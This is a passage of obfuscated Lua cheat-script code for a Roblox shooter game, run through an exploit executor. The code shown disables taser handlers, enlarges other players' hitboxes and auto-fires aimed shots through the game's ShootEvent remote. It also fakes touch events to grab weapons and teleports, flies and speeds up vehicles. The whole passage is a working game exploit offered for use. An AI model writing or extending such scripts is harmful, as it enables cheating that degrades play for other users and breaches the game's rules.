	["rbxassetid://111090572475133"] = true,
	["rbxassetid://113267949064300"] = true,
	["rbxassetid://131326339350805"] = true,
	["rbxassetid://18665825805"] = true,
	["rbxassetid://215384594"] = true,
}
pcall(function()
	for _fv, _fw in ipairs(game:GetService("ReplicatedStorage"):GetDescendants()) do
		if _fw:IsA("Animation") then
			_fu[_fw.AnimationId] = true
		end
	end
end)
local function _fx(_fy)
	local _fz = _fy.Animation and _fy.Animation.AnimationId
	if not _fz or _fu[_fz] then
		return
	end
	if _fs[_fy] then
		task.cancel(_fs[_fy])
	end
	_fs[_fy] = task.spawn(function()
		repeat
			_fy:AdjustWeight((0), (0))
			task.wait()
		until not(_fy.IsPlaying and _l.AntiInvisibleEnabled)
		_fs[_fy] = nil
	end)
end
local function _fA(_fB)
	local _fC = _fB:WaitForChild("Humanoid", (5))
	if not _fC then
		return
	end
	local _fD = _fC:WaitForChild("Animator", (5))
	if not _fD then
		return
	end
	local _fF = _fD.AnimationPlayed:Connect(function(_fE)
		if _l.AntiInvisibleEnabled then
			_fx(_fE)
		end
	end)
	_ft[_fB] = _fF
	for _fG, _fH in ipairs(_fD:GetPlayingAnimationTracks()) do
		if _l.AntiInvisibleEnabled then
			_fx(_fH)
		end
	end
end
local function _fI(_fJ)
	if _fJ == _g then
		return
	end
	if _fJ.Character then
		task.spawn(_fA, _fJ.Character)
	end
	_fJ.CharacterAdded:Connect(function(_fK)
		task.spawn(_fA, _fK)
	end)
end
for _fL, _fM in ipairs(_a:GetPlayers()) do
	_fI(_fM)
end
_a.PlayerAdded:Connect(_fI)
getgenv().SetAntiInvisibleEnabled = function(_fN)
	_l.AntiInvisibleEnabled = _fN == true
end
local _fO = "rbxassetid://1095708"
local _fP = "rbxassetid://101851696"
local _fQ = "rbxassetid://101851254"
local function _fR(_fS)
	local _fT = _fS:FindFirstChild("Head")
	if not _fT then
		return
	end
	_fT.Transparency = (1)
	_fT.CanCollide = false
	local _fU = _fT:FindFirstChildOfClass("Decal")
	if _fU then
		_fU:Destroy()
	end
	for _fV, _fW in ipairs(_fT:GetChildren()) do
		if _fW:IsA("SpecialMesh") or _fW:IsA("CharacterMesh") then
			_fW:Destroy()
		end
	end
	local _fX = Instance.new("SpecialMesh")
	_fX.MeshType = Enum.MeshType.FileMesh
	_fX.MeshId = _fO
	_fX.Scale = Vector3.new(0.001, 0.001, 0.001)
	_fX.Parent = _fT
end
local function _fY(_fZ)
	local _ga = _fZ:FindFirstChild("Right Leg")
	if not _ga then
		return
	end
	for _gb, _gc in ipairs(_ga:GetChildren()) do
		if _gc:IsA("SpecialMesh") or _gc:IsA("CharacterMesh") then
			_gc:Destroy()
		end
	end
	local _gd = Instance.new("SpecialMesh")
	_gd.MeshType = Enum.MeshType.FileMesh
	_gd.MeshId = _fP
	_gd.TextureId = _fQ
	_gd.Scale = Vector3.new((1), (1), (1))
	_gd.Parent = _ga
end
getgenv().SetHeadlessEnabled = function(_ge)
	_l.HeadlessEnabled = _ge == true
	if _l.HeadlessEnabled and _g.Character then
		_fR(_g.Character)
	end
end
getgenv().SetKorbloxEnabled = function(_gf)
	_l.KorbloxEnabled = _gf == true
	if _l.KorbloxEnabled and _g.Character then
		_fY(_g.Character)
	end
end
_g.CharacterAdded:Connect(function(_gg)
	task.wait((1))
	if _l.HeadlessEnabled then
		_fR(_gg)
	end
	if _l.KorbloxEnabled then
		_fY(_gg)
	end
end)
local _gh = {}
local function _gi()
	for _gj, _gk in _gh do
		_gk:Disconnect()
	end
	_gh = {}
end
local as2 = false
local _gr = false
local _gs = nil
local function _gt()
	if _gs then
		_gs:Disconnect()
		_gs = nil
	end
	_gs = task.spawn(function()
		local _gu = nil
		pcall(function()
			_gu = ReplicatedStorage:WaitForChild("GunRemotes", (5)):WaitForChild("PlayerTased", (5))
		end)
		while _gr do
			if _gu then
				local _gv, _gw = pcall(getconnections, _gu.OnClientEvent)
				if _gv then
					for _gx, _gy in _gw do
						_gy:Disable()
					end
				end
			end
			task.wait(0.5)
		end
	end)
end
local function _gz()
	_gr = false
	if _gs then
		_gs:Disconnect()
		_gs = nil
	end
	pcall(function()
		local _gA = ReplicatedStorage:WaitForChild("GunRemotes", (5)):WaitForChild("PlayerTased", (5))
		local _gB, _gC = pcall(getconnections, _gA.OnClientEvent)
		if _gB then
			for _gD, _gE in _gC do
				_gE:Enable()
			end
		end
	end)
end
function setAntiTaseEnabled(_gF)
	_gr = _gF
	if _gF then
		_gt()
	else
		_gz()
	end
end
local _gG = nil
local _gH = {
	"M9",
	"Revolver",
	"MP5",
	"AK-47",
	"M4A1",
	"FAL",
	"Remington 870",
	"M700"
}
local _gI = {}
local _gJ = {}
local function _gK()
	local _gL = {}
	local _gM = _g:FindFirstChild("Backpack")
	if _gM then
		for _gN, _gO in ipairs(_gM:GetChildren()) do
			if _gO:IsA("Tool") and table.find(_gH, _gO.Name) then
				table.insert(_gL, _gO.Name)
			end
		end
	end
	local _gP = _g.Character
	local _gQ = _gP and _gP:FindFirstChildOfClass("Tool")
	if _gQ and table.find(_gH, _gQ.Name) and not table.find(_gL, _gQ.Name) then
		table.insert(_gL, _gQ.Name)
	end
	_gI = _gL
end
local function _gR()
	for _gS, _gT in ipairs(_gJ) do
		_gT:Disconnect()
	end
	_gJ = {}
end
local function _gU(_gV)
	_gR()
	local _gW = _g:FindFirstChild("Backpack")
	if _gW then
		table.insert(_gJ, _gW.ChildAdded:Connect(function(_gX)
			if _gX:IsA("Tool") then
				_gK()
			end
		end))
		table.insert(_gJ, _gW.ChildRemoved:Connect(function(_gY)
			if _gY:IsA("Tool") then
				_gK()
			end
		end))
	end
	if _gV then
		table.insert(_gJ, _gV.ChildAdded:Connect(function(_gZ)
			if _gZ:IsA("Tool") then
				_gK()
			end
		end))
		table.insert(_gJ, _gV.ChildRemoved:Connect(function(_ha)
			if _ha:IsA("Tool") then
				_gK()
			end
		end))
	end
	_gK()
end
_gU(_g.Character)
_g.CharacterAdded:Connect(function(_hb)
	task.wait(0.1)
	_gU(_hb)
end)
local function _hc()
	if _gG then
		pcall(task.cancel, _gG)
		_gG = nil
	end
	_gG = task.spawn(function()
		while _l.GunSwitchEnabled do
			local _hd = _g.Character
			if not _hd or not _hd:FindFirstChild("Humanoid") or _hd.Humanoid.Health <= (0) then
				task.wait()
				continue
			end
			local _he = _hd.Humanoid
			local _hf = _l.GunSwitchCycleAll and _gI or _l.GunSwitchList
			if not _hf or #_hf == (0) then
				task.wait()
				continue
			end
			for _hg, _hh in ipairs(_hf) do
				if not _l.GunSwitchEnabled then
					break
				end
				local _hi = _g.Backpack:FindFirstChild(_hh)
				if _hi then
					pcall(function()
						_he:EquipTool(_hi)
					end)
				end
				task.wait(_l.GunSwitchDelay)
			end
		end
	end)
end
getgenv().ToggleGunSwitch = function(_hj)
	_l.GunSwitchEnabled = _hj == true
	if _l.GunSwitchEnabled then
		_hc()
	else
		if _gG then
			pcall(task.cancel, _gG)
			_gG = nil
		end
		local _hk = _g.Character
		local _hl = _hk and _hk:FindFirstChildOfClass("Humanoid")
		if _hl then
			_hl:UnequipTools()
		end
	end
end
_g.CharacterAdded:Connect(function()
	if _l.GunSwitchEnabled then
		task.wait(0.1)
		_hc()
	end
end)
local _hm = {}
local function _hn(_ho)
	if not _ho or not _ho.Parent then
		return
	end
	_ho.Size = Vector3.new((2), (2), (1))
	_ho.Transparency = (1)
	_ho.CanCollide = false
	_ho.Material = Enum.Material.Plastic
	_ho.Shape = Enum.PartType.Block
end
local function _hp(_hq)
	if _hq == _g then
		return
	end
	local _hr = _hq.Character
	if not _hr then
		return
	end
	local _hs = _hr:FindFirstChild("HumanoidRootPart")
	if not _hs then
		return
	end
	local _ht = _hr:FindFirstChildOfClass("Humanoid")
	local _hu = _ht and (_ht.Sit or _ht.SeatPart ~= nil)
	if _hu then
		if _hm[_hs] then
			_hn(_hs)
			_hm[_hs] = nil
		end
		return
	end
	if _l.HitboxTeamCheck and _g.Team and _hq.Team == _g.Team then
		if _hm[_hs] then
			_hn(_hs)
			_hm[_hs] = nil
		end
		return
	end
	local _hv = _l.HitboxSize or (1)
	_hs.Size = Vector3.new(_hv, _hv, _hv)
	_hs.Transparency = _l.HitboxTransparency or 0.5
	_hs.CanCollide = false
	_hs.Material = Enum.Material.ForceField
	_hs.Shape = (_l.HitboxShape == "Ball") and Enum.PartType.Ball or Enum.PartType.Block
	_hm[_hs] = true
end
_c.Heartbeat:Connect(function()
	if not _l.HitboxExpanderEnabled then
		for _hw in pairs(_hm) do
			_hn(_hw)
		end
		table.clear(_hm)
		return
	end
	for _hx, _hy in ipairs(_a:GetPlayers()) do
		if _hy ~= _g and _hy.Character then
			_hp(_hy)
		end
	end
end)
_a.PlayerRemoving:Connect(function(_hz)
	if _hz.Character then
		local _hA = _hz.Character:FindFirstChild("HumanoidRootPart")
		if _hA then
			_hm[_hA] = nil
		end
	end
end)
local _hB = false
local _hC = nil
local function _hD(_hE)
	if _hB then
		return
	end
	_hB = true
	local _hF = _g.Character
	local _hG = _hF and _hF:FindFirstChild("HumanoidRootPart")
	if not(_hF and _hG) then
		_hB = false
		return
	end
	if _hF:FindFirstChild("ForceField") then
		_hB = false
		return
	end
	if _g.Backpack:FindFirstChild(_hE) or _hF:FindFirstChild(_hE) then
		_hB = false
		return
	end
	local _hH
	for _hI, _hJ in ipairs(workspace:GetDescendants()) do
		if _hJ.Name == "TouchGiver" and _hJ:GetAttribute("ToolName") == _hE then
			_hH = _hJ:FindFirstChildWhichIsA("BasePart")
			break
		end
	end
	if not _hH then
		_hB = false
		return
	end
	game:GetService("StarterGui"):SetCore("SendNotification", {
		Title = "Get Weapons",
		Text = "Trying to get " .. _hE .. "...",
		Duration = (3),
	})
	local _hK = _hH.CFrame
	local _hL = _hK - Vector3.new((0), 15.5, (0))
	_hH.CanTouch = true
	_hH.CFrame = _hL
	_hG.Anchored = true
	_hF:PivotTo(_hL + Vector3.new((0), (5), (0)))
	task.wait(0.25)
	firetouchinterest(_hH, _hG, false)
	task.wait(0.3)
	firetouchinterest(_hH, _hG, true)
	if _hH and _hH.Parent then
		_hH.CFrame = _hK
	end
	local function _hM()
		_hF = _g.Character
		return _g.Backpack:FindFirstChild(_hE) ~= nil or (_hF and _hF:FindFirstChild(_hE) ~= nil)
	end
	local _hN = false
	local _hO = (0)
	while _hO < (3) do
		if _hM() then
			_hN = true
			break
		end
		task.wait(0.1)
		_hO = _hO + 0.1
	end
	if not _hN then
		_hO = (0)
		while _hO < 2.5 do
			if _hM() then
				_hN = true
				break
			end
			task.wait(0.1)
			_hO = _hO + 0.1
		end
	end
	if _hN then
		game:GetService("StarterGui"):SetCore("SendNotification", {
			Title = "Get Weapons",
			Text = "Successfully got " .. _hE .. "!",
			Duration = (3),
		})
	else
		game:GetService("StarterGui"):SetCore("SendNotification", {
			Title = "Get Weapons",
			Text = "Failed to get " .. _hE .. ".",
			Duration = (3),
		})
	end
	_hG.Anchored = false
	_hB = false
end
getgenv().GetWeapons = function()
	task.spawn(function()
		local _hP = _g.Character
		local _hQ = _hP and _hP:FindFirstChild("HumanoidRootPart")
		if _hQ then
			_hC = _hQ.CFrame
		end
		for _hR, _hS in ipairs(_l.GetWeaponsList) do
			_hD(_hS)
		end
		_hP = _g.Character
		if _hP and _hC then
			_hP:PivotTo(_hC)
		end
	end)
end
_g.CharacterAdded:Connect(function(_hT)
	if not _l.AutoGetWeapons then
		return
	end
	task.spawn(function()
		_hT:WaitForChild("HumanoidRootPart", (5))
		local _hU = tick()
		while _hT:FindFirstChild("ForceField") and tick() - _hU < (10) do
			task.wait(0.25)
		end
		task.wait(0.5)
		if _g.Character == _hT then
			getgenv().GetWeapons()
		end
	end)
end)
_c.Heartbeat:Connect(function()
	local _hV = _g.Character
	if not _hV then
		return
	end
	local _hW = _hV:FindFirstChild("AntiJump")
	if _hW then
		_hW.Disabled = _l.InfiniteStamina
	end
	if _l.WalkSpeedEnabled then
		local _hX = _hV:FindFirstChildOfClass("Humanoid")
		if _hX then
			_hX.WalkSpeed = _l.WalkSpeed or (16)
		end
	end
end)
local _hY = workspace:WaitForChild("CarContainer")
local _hZ = {}
local _ia = {}
local function _ib()
	_hZ = {}
	_ia = {}
	for _ic, _id in ipairs(_hY:GetChildren()) do
		local _ie = _id:FindFirstChild("VehicleSeat", true)
		if _ie and _id:FindFirstChild("Wheels") and not _ie.Occupant then
			table.insert(_hZ, _id.Name)
			_ia[_id.Name] = _id
		end
	end
end
local _if = nil
local _ig = nil
local function _ih(_ii)
	local _ij = _ii
	local _ik = (0)
	while _ij and _ij.Parent and _ij.Parent ~= _hY do
		_ij = _ij.Parent
		_ik += (1)
		if _ik > (20) then
			return nil
		end
	end
	if _ij and _ij.Parent == _hY then
		return _ij
	end
	return nil
end
local function _il(_im, _in)
	if _in and _in:IsA("VehicleSeat") then
		_if = _ih(_in)
	else
		_if = nil
	end
end
local function _io(_ip)
	task.spawn(function()
		local _iq = _ip:WaitForChild("Humanoid", (5))
		if not _iq or not _ip.Parent then
			return
		end
		if _ig then
			_ig:Disconnect()
			_ig = nil
		end
		_if = nil
		_ig = _iq.Seated:Connect(_il)
	end)
end
if _g.Character then
	_io(_g.Character)
end
_g.CharacterAdded:Connect(_io)
local function _ir()
	return _if
end
local function _is()
	local _it = _ir()
	if not _it then
		return
	end
	local _iu = _it:FindFirstChild("Body") and _it.Body:FindFirstChild("Main")
	if not _iu then
		return
	end
	_it.PrimaryPart = _iu
	local _iv = _iu.CFrame
	local _iw, _ix, _iy = _iv:ToEulerAnglesYXZ()
	local _iz = CFrame.new(_iv.Position) * CFrame.Angles(_iw + math.pi, _ix, _iy)
	_it:PivotTo(_iz)
end
local function _iA(_iB)
	local _iC = _ia[_iB]
	if not _iC or not _iC:IsA("Model") then
		return false
	end
	local _iD = _g.Character
	local _iE = _iD and _iD:FindFirstChild("HumanoidRootPart")
	if not _iE then
		return false
	end
	local _iF = _iC:FindFirstChild("Body")
	local _iG = _iF and _iF:FindFirstChild("Main")
	if not _iG then
		return false
	end
	local _iH = _iC:FindFirstChild("VehicleSeat", true)
	if not _iH then
		return false
	end
	local _iI = _iE.Position + Vector3.new((0), (3), (0))
	local _iJ = _iG.CFrame
	local _iK, _iL, _iM = _iJ:ToEulerAnglesYXZ()
	local _iN = CFrame.new(_iI) * CFrame.Angles(_iK, _iL, _iM)
	local _iO = {}
	for _iP, _iQ in ipairs(_iC:GetDescendants()) do
		if _iQ:IsA("BasePart") then
			table.insert(_iO, {
				part = _iQ,
				wasAnchored = _iQ.Anchored,
				wasCanCollide = _iQ.CanCollide
			})
			_iQ.Anchored = true
			_iQ.CanCollide = false
		end
	end
	_iC.PrimaryPart = _iG
	local _iR = {}
	for _iS, _iT in ipairs(_iD:GetDescendants()) do
		if _iT:IsA("BasePart") then
			table.insert(_iR, {
				part = _iT,
				wasCanCollide = _iT.CanCollide
			})
			_iT.CanCollide = false
		end
	end
	local _iU = false
	for _iV = 1, 20 do
		pcall(function()
			_iC:PivotTo(_iN)
		end)
		task.wait()
		local _iW = (_iG.Position - _iI).Magnitude
		if _iW < (5) then
			_iU = true
			break
		end
		if _iV % (5) == (0) then
			_iN = CFrame.new(_iI + Vector3.new(math.random(-2, (2)), (0), math.random(-2, (2)))) * CFrame.Angles(_iK, _iL, _iM)
		end
	end
	task.spawn(function()
		for _iX = 1, 20 do
			if not _iD or not _iD:FindFirstChild("HumanoidRootPart") then
				break
			end
			pcall(function()
				_iD:PivotTo(_iH.CFrame + Vector3.new((0), (1), (0)))
			end)
			task.wait()
			local _iY = _iD:FindFirstChild("HumanoidRootPart")
			if _iY and (_iY.Position - _iH.Position).Magnitude < (3) then
				break
			end
		end
	end)
	task.wait(0.2)
	local _iZ
	_iZ = _c.RenderStepped:Connect(function()
		_iZ:Disconnect()
		for _ja, _jb in ipairs(_iR) do
			if _jb.part and _jb.part.Parent then
				_jb.part.CanCollide = _jb.wasCanCollide
			end
		end
		for _jc, _jd in ipairs(_iO) do
			if _jd.part and _jd.part.Parent then
				_jd.part.Anchored = _jd.wasAnchored
				_jd.part.CanCollide = _jd.wasCanCollide
			end
		end
	end)
	return _iU
end
getgenv().FlipVehicle = function()
	_is()
end
getgenv().RefreshCarList = function()
	_ib()
	return _hZ
end
getgenv().BringCar = function(_je)
	if _je then
		_iA(_je)
	end
end
getgenv().TeleportToCar = function(_jf)
	local _jg = _ia[_jf]
	if _jg then
		local _jh = _jg:FindFirstChild("VehicleSeat", true)
		if _jh and _g.Character then
			_g.Character:MoveTo(_jh.Position)
		end
	end
end
task.spawn(function()
	local _ji = (1)
	local _jj = 0.1
	local _jk, _jl, _jm = nil, nil, nil
	while true do
		task.wait()
		if not _l.VehicleFlyEnabled then
			_jk, _jl, _jm = nil, nil, nil
			if workspace:FindFirstChild("CarPart") then
				workspace.CarPart:Destroy()
			end
			continue
		end
		local _jn = _ir()
		if not _jn then
			if workspace:FindFirstChild("CarPart") then
				workspace.CarPart:Destroy()
			end
			_jk, _jl, _jm = nil, nil, nil
			continue
		end
		local _jo = _jn:FindFirstChild("Body") and _jn.Body:FindFirstChild("Main")
		if not _jo then
			continue
		end
		_jn.PrimaryPart = _jo
		local _jp = _jo.CFrame
		local _jq = _jp.Position
		local _jr = _l.VehicleFlyHeight or (0)
		if not workspace:FindFirstChild("CarPart") then
			local _js = Instance.new("Part")
			_js.Size = Vector3.new((100), (1), (100))
			_js.Name = "CarPart"
			_js.Anchored = true
			_js.CanCollide = true
			_js.Material = Enum.Material.SmoothPlastic
			_js.Color = Color3.fromRGB((100), (100), (100))
			_js.Transparency = (1)
			_js.Parent = workspace
		end
		if not _jk then
			_jk = _jq.Y
			_jl = _jk + _jr
			_jm = _jr
		elseif _jr ~= _jm then
			_jl = _jk + _jr
			_jm = _jr
		end
		if _jq.Y < _jl - _jj then
			local _jt, _ju, _jv = _jp:ToEulerAnglesYXZ()
			local _jw = math.min(_jq.Y + _ji, _jl)
			_jn:PivotTo(CFrame.new(Vector3.new(_jq.X, _jw, _jq.Z)) * CFrame.Angles(_jt, _ju, _jv))
		elseif _jq.Y > _jl + _jj then
			local _jx, _jy, _jz = _jp:ToEulerAnglesYXZ()
			local _jA = math.max(_jq.Y - _ji, _jl)
			_jn:PivotTo(CFrame.new(Vector3.new(_jq.X, _jA, _jq.Z)) * CFrame.Angles(_jx, _jy, _jz))
		end
	end
end)
_c.Heartbeat:Connect(function()
	pcall(function()
		local _jB = workspace:FindFirstChild("CarPart")
		if not _jB then
			return
		end
		local _jC = _ir()
		if not _jC or not _jC:FindFirstChild("Wheels") then
			return
		end
		local _jD = _jC.Wheels:FindFirstChildWhichIsA("BasePart")
		if not _jD then
			return
		end
		_jB.Position = Vector3.new(_jD.Position.X, _jD.Position.Y - 1.3, _jD.Position.Z)
	end)
end)
local _jE = (5)
local _jF = (5)
_c.RenderStepped:Connect(function()
	local _jG = _ir()
	if _jG then
		local _jH = _jG:FindFirstChild("RWD")
		local _jI = _jG:FindFirstChild("LW") and _jG.LW:FindFirstChild("VS")
		local _jJ = _jG:FindFirstChild("RW") and _jG.RW:FindFirstChild("VS")
		local _jK = _jG:FindFirstChild("Body") and _jG.Body:FindFirstChild("VehicleSeat")
		if _jH and _jI and _jJ and _jK then
			if _l.VehicleMaxSpeedEnabled then
				local _jL = _l.VehicleMaxSpeed or (110)
				_jH.MaxSpeed = _jL
				_jI.MaxSpeed = _jL
				_jJ.MaxSpeed = _jL
				_jK.MaxSpeed = _jL
				_jH.Torque = _jE
				_jI.Torque = _jE
				_jJ.Torque = _jE
				_jK.Torque = _jE
				_jH.TurnSpeed = _jF
				_jI.TurnSpeed = _jF
				_jJ.TurnSpeed = _jF
				_jK.TurnSpeed = _jF
			else
				_jH.TurnSpeed = (1)
				_jI.TurnSpeed = (1)
				_jJ.TurnSpeed = (1)
				_jK.TurnSpeed = (1)
			end
		end
	end
end)
local _jM = game:GetService("ReplicatedStorage")
pcall(function()
	local _jN = _jM:WaitForChild("GunRemotes", (5))
	if _jN then
		_q = _jN:WaitForChild("ShootEvent", (5))
	end
end)
local _jO = nil
pcall(function()
	local _jP = _jM:WaitForChild("SharedModules", (5))
	local _jQ = _jP and _jP:WaitForChild("GunTracers", (5))
	if _jQ then
		_jO = require(_jQ)
	end
end)
local function _jR()
	local _jS = _g.Character
	if not _jS then
		return nil
	end
	for _jT, _jU in ipairs(_jS:GetChildren()) do
		if _jU:IsA("Tool") then
			return _jU
		end
	end
	return nil
end
local _jV = RaycastParams.new()
_jV.FilterType = Enum.RaycastFilterType.Exclude
_jV.CollisionGroup = "ClientBullet"
local _jW = {}
local _jX = false
local function _jY(_jZ, _ka)
	local _kb, _kc = pcall(function()
		return _g.PlayerGui:WaitForChild("Home", (3)):WaitForChild("hud", (3)):WaitForChild("BottomRightFrame", (3)):WaitForChild("GunFrame", (3))
	end)
	if not _kb or not _kc then
		return
	end
	local _kd = _kc:FindFirstChild("BulletsLabel")
	if not _kd then
		return
	end
	local _ke = _jZ:GetAttribute("Behavior")
	if _ke == "Sniper" then
		local _kf = _jZ:GetAttribute("StoredAmmo") or (0)
		_kd.Text = _ka .. " | " .. _kf
	else
		local _kg = _jZ:GetAttribute("MaxAmmo") or _ka
		_kd.Text = _ka .. "/" .. _kg
	end
end
local function _kh(_ki, _kj, _kk, _kl)
	local _km = math.random()
	local _kn = _ki:GetAttribute("Behavior")
	if _kn == "Sniper" or _kn == "Shotgun" then
		_km = math.sqrt(_km)
	end
	local _ko = _ki:GetAttribute("Range") or (1000)
	local _kp = CFrame.new(_kj, _kk)
	local _kq = (360) - (720) * math.random()
	local _kr = (_kp * CFrame.Angles((0), (0), math.rad(_kq)) * CFrame.Angles((0), _km * _kl, (0))).LookVector * _ko
	_jX = true
	local _ks = workspace:Raycast(_kj, _kr, _jV)
	_jX = false
	local _kt = _ks and _ks.Instance or nil
	local _ku = _ks and _ks.Position or (_kj + _kr)
	return _kt, _ku
end
local function _kv(_kw)
	if not _kw or not _q then
		return
	end
	if not _o or not _o.Parent then
		return
	end
	local _kx = _kw:GetAttribute("Behavior")
	local _ky = _kw:GetAttribute("Local_ReloadSession") or (0)
	local _kz = _kw:GetAttribute("Local_CurrentAmmo") or (0)
	if _ky ~= (0) then
		return
	end
	if _kz <= (0) then
		return
	end
	local _kA = _g.Character
	local _kB = _kA and _kA:FindFirstChild("Head")
	if not _kB then
		return
	end
	local _kC = _kB.Position
	_jV.FilterDescendantsInstances = {
		_kA
	}
	local _kD = _o.Position
	local _kE = _cO(_kC, _kD - _kC)
	if _kE then
		_kD = _kC + _kE
	end
	local _kF = _kw:GetAttribute("ProjectileCount") or (1)
	local _kG = _kw:GetAttribute("SpreadRadius") or (0)
	local _kH = _kw:FindFirstChild("Muzzle")
	local _kI = _kH and _kH.Position or _kC
	local _kJ = {}
	for _kK = 1, _kF do
		local _kL, _kM = _kh(_kw, _kC, _kD, _kG)
		table.insert(_kJ, {
			_kC,
			_kM,
			_kL
		})
		if _jO then
			pcall(function()
				if _kx == "Sniper" then
					_jO.createSniper(_kI, _kM)
				elseif _kx == "Taser" then
					_jO.createTaser(_kI, _kM)
				else
					_jO.createBullet(_kI, _kM)
				end
			end)
		end
	end
	_q:FireServer(_kJ)
	local _kN = _kz - (1)
	_kw:SetAttribute("Local_CurrentAmmo", _kN)
	_jY(_kw, _kN)
	pcall(function()
		local _kO = _kw:FindFirstChild("Handle")
		if _kO then
			local _kP = _kO:FindFirstChild("ShootSound")
			if _kP then
				local _kQ = _kP:Clone()
				_kQ.Parent = _kO
				_kQ:Play()
				game:GetService("Debris"):AddItem(_kQ, (5))
			end
			local _kR = _kO:FindFirstChild("Flare")
			if _kR then
				_kR.Enabled = true
				task.delay(0.05, function()
					if _kR then
						_kR.Enabled = false
					end
				end)
			end
		end
	end)
end
_c.Heartbeat:Connect(function()
	if not _q then
		return
	end
	if not _l.Enabled or not _l.Autoshoot then
		return
	end
	if not _o or not _o.Parent then
		return
	end
	local _kS = _g.Character
	local _kT = _kS and _kS:FindFirstChildOfClass("Humanoid")
	if not _kT or _kT.Health <= (0) then
		return
	end
	local _kU = _jR()
	if not _kU then
		return
	end
	local _kV = _kU:GetAttribute("FireRate") or 0.1
	local _kW = _kU:GetAttribute("AutoFire")
	if not _kW then
		_kV = _kV * 1.5
	end
	if _kU.Name == "Remington 870" then
		_kV = 0.45
	end
	local _kX = _jW[_kU.Name] or (0)
	if (tick() - _kX) < _kV then
		return
	end
	_jW[_kU.Name] = tick()
	_kv(_kU)
end)
_d.InputBegan:Connect(function(_kY, _kZ)
	if _kZ then
		return
	end
	if _l.FastSwitchKeyCode and _kY.KeyCode == _l.FastSwitchKeyCode then
		return
	end
	if _l.VehicleFlyKeyCode and _kY.KeyCode == _l.VehicleFlyKeyCode then
		_l.VehicleFlyEnabled = not _l.VehicleFlyEnabled
		return
	end
	if _kY.KeyCode == Enum.KeyCode.E or _kY.KeyCode == Enum.KeyCode.LeftControl then
		_l.Enabled = not _l.Enabled
		if _s then
			_s.Visible = _l.Enabled and _l.FOVEnabled
		end
		if not _l.Enabled then
			_o = nil
			_n = nil
		end
	end
end)
_g.CharacterAdded:Connect(function()
	_i.CameraType = Enum.CameraType.Custom
	if _l.ESPEnabled then
		task.wait(0.5)
		updateESP()
	end
end)
local _la = {
	["Gray Skybox"] = {
		SkyboxBk = "rbxassetid://154987705",
		SkyboxDn = "rbxassetid://154987705",
		SkyboxFt = "rbxassetid://154987705",
		SkyboxLf = "rbxassetid://154987705",
		SkyboxRt = "rbxassetid://154987705",
		SkyboxUp = "rbxassetid://154987705"
	},
	["2knw & Donk666 Skybox"] = {
		SkyboxBk = "rbxassetid://121222457209872",
		SkyboxDn = "rbxassetid://121222457209872",
		SkyboxFt = "rbxassetid://121222457209872",
		SkyboxLf = "rbxassetid://121222457209872",
		SkyboxRt = "rbxassetid://121222457209872",
		SkyboxUp = "rbxassetid://121222457209872"
	},
	["Snow Skybox"] = {
		SkyboxBk = "rbxassetid://155657655",
		SkyboxDn = "rbxassetid://155674246",
		SkyboxFt = "rbxassetid://155657609",
		SkyboxLf = "rbxassetid://155657671",
		SkyboxRt = "rbxassetid://155657619",
		SkyboxUp = "rbxassetid://155674931"
	},
	["Cartoon Skybox"] = {
		SkyboxBk = "rbxassetid://15114954171",
		SkyboxDn = "rbxassetid://15114958869",
		SkyboxFt = "rbxassetid://15114963740",
		SkyboxLf = "rbxassetid://15114957947",
		SkyboxRt = "rbxassetid://15114955238",
		SkyboxUp = "rbxassetid://15114948718"
	},
	["Lince Skybox"] = {
		SkyboxBk = "rbxassetid://102112718813044",
		SkyboxDn = "rbxassetid://102112718813044",
		SkyboxFt = "rbxassetid://102112718813044",
		SkyboxLf = "rbxassetid://102112718813044",
		SkyboxRt = "rbxassetid://102112718813044",
		SkyboxUp = "rbxassetid://102112718813044"
	},
	["Red Skybox"] = {
		SkyboxBk = "rbxassetid://401664839",
		SkyboxDn = "rbxassetid://401664862",
		SkyboxFt = "rbxassetid://401664960",
		SkyboxLf = "rbxassetid://401664881",
		SkyboxRt = "rbxassetid://401664901",
		SkyboxUp = "rbxassetid://401664936"
	},
	["Slam Skybox"] = {
		SkyboxBk = "rbxassetid://111576755001670",
		SkyboxDn = "rbxassetid://111576755001670",
		SkyboxFt = "rbxassetid://111576755001670",
		SkyboxLf = "rbxassetid://111576755001670",
		SkyboxRt = "rbxassetid://111576755001670",
		SkyboxUp = "rbxassetid://111576755001670"
	},
	["Green Eyeball Skybox"] = {
		SkyboxBk = "rbxassetid://113857258921684",
		SkyboxDn = "rbxassetid://131099902234134",
		SkyboxFt = "rbxassetid://98342317659302",
		SkyboxLf = "rbxassetid://130914716725043",
		SkyboxRt = "rbxassetid://93970360759256",
		SkyboxUp = "rbxassetid://135000456639127"
	},
	["Morioh Skybox"] = {
		SkyboxBk = "rbxassetid://414118015",
		SkyboxDn = "rbxassetid://414117901",
		SkyboxFt = "rbxassetid://414117817",
		SkyboxLf = "rbxassetid://414118150",
		SkyboxRt = "rbxassetid://414118255",
		SkyboxUp = "rbxassetid://414118438"
	},
	["Rainy Skybox"] = {
		SkyboxBk = "rbxassetid://4498828382",
		SkyboxDn = "rbxassetid://4498828812",
		SkyboxFt = "rbxassetid://4498829917",
		SkyboxLf = "rbxassetid://4498830911",
		SkyboxRt = "rbxassetid://4498830417",
		SkyboxUp = "rbxassetid://4498831746"
	},
	["Rusk1ddski Skybox"] = {
		SkyboxBk = "rbxassetid://139878758241374",
		SkyboxDn = "rbxassetid://139878758241374",
		SkyboxFt = "rbxassetid://139878758241374",
		SkyboxLf = "rbxassetid://139878758241374",
		SkyboxRt = "rbxassetid://139878758241374",
		SkyboxUp = "rbxassetid://139878758241374"
	}
}
local _lb = "ForcedSky"
local _lc = nil
function setSkybox(_ld)
	_lc = _ld
	for _le, _lf in ipairs(_e:GetChildren()) do
		if _lf:IsA("Sky") then
			pcall(function()
				_lf:Destroy()
			end)
		end
	end
	_m = nil
	if _ld == "None" or not _ld then
		return
	end
	local _lg = _la[_ld]
	if not _lg then
		return
	end
	local _lh = Instance.new("Sky")
	_lh.Name = _lb
	for _li, _lj in pairs(_lg) do
		_lh[_li] = _lj
	end
	_lh.Parent = _e
	_m = _lb
end
_e.ChildAdded:Connect(function(_lk)
	if not _lk:IsA("Sky") then
		return
	end
	if _lk.Name == _lb then
		return
	end
	task.defer(function()
		if _lk.Parent then
			pcall(function()
				_lk:Destroy()
			end)
		end
		if _lc and _lc ~= "None" then
			setSkybox(_lc)
		end
	end)
end)
_g.CharacterAdded:Connect(function()
	if _lc and _lc ~= "None" then
		task.wait(0.3)
		setSkybox(_lc)
	end
end)
task.spawn(function()
	while true do
		task.wait(1.5)
